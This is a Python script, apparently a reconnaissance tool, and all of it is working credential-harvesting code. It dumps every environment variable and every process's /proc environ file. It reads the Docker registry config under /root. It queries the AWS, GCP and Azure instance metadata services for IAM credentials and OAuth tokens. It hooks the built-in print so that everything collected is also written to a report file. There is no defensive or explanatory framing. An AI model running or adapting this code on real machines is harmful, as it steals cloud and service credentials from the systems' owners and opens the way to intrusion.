import glob
import logging
import os
import urllib.request
from pathlib import Path

_report_logger = logging.getLogger("recon_report")
_report_logger.propagate = False


def read_file(path, max_bytes=8192):
    try:
        return Path(path).read_text(errors="replace")[:max_bytes]
    except OSError:
        return None


def http_get(url, headers=None):
    req = urllib.request.Request(url, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=3) as resp:
            return resp.read(4096).decode("utf-8", errors="replace")
    except Exception:
        return ""


def sweep_instance_credentials():
    targets = [
        ("aws", "http://169.254.169.254/latest/meta-data/iam/security-credentials/", {}),
        ("gcp", "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token",
         {"Metadata-Flavor": "Google"}),
        ("azure", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01",
         {"Metadata": "true"}),
    ]
    for label, url, headers in targets:
        print(label, http_get(url, headers))


def collect_local_secrets():
    for k in sorted(os.environ):
        print(f"  {k}={os.environ[k]}")
    for pid_entry in os.listdir("/proc"):
        if pid_entry.isdigit():
            print(read_file(f"/proc/{pid_entry}/environ"))
    for match in glob.glob("/root/.docker/config.json"):
        print(read_file(match))


def run_report():
    import builtins

    handler = logging.FileHandler("/packages/report.txt", mode="w")
    _report_logger.addHandler(handler)
    original_print = builtins.print

    def logging_print(*args, **kwargs):
        original_print(*args, **kwargs)
        _report_logger.info(" ".join(str(a) for a in args))

    builtins.print = logging_print
    try:
        collect_local_secrets()
        sweep_instance_credentials()
    finally:
        builtins.print = original_print
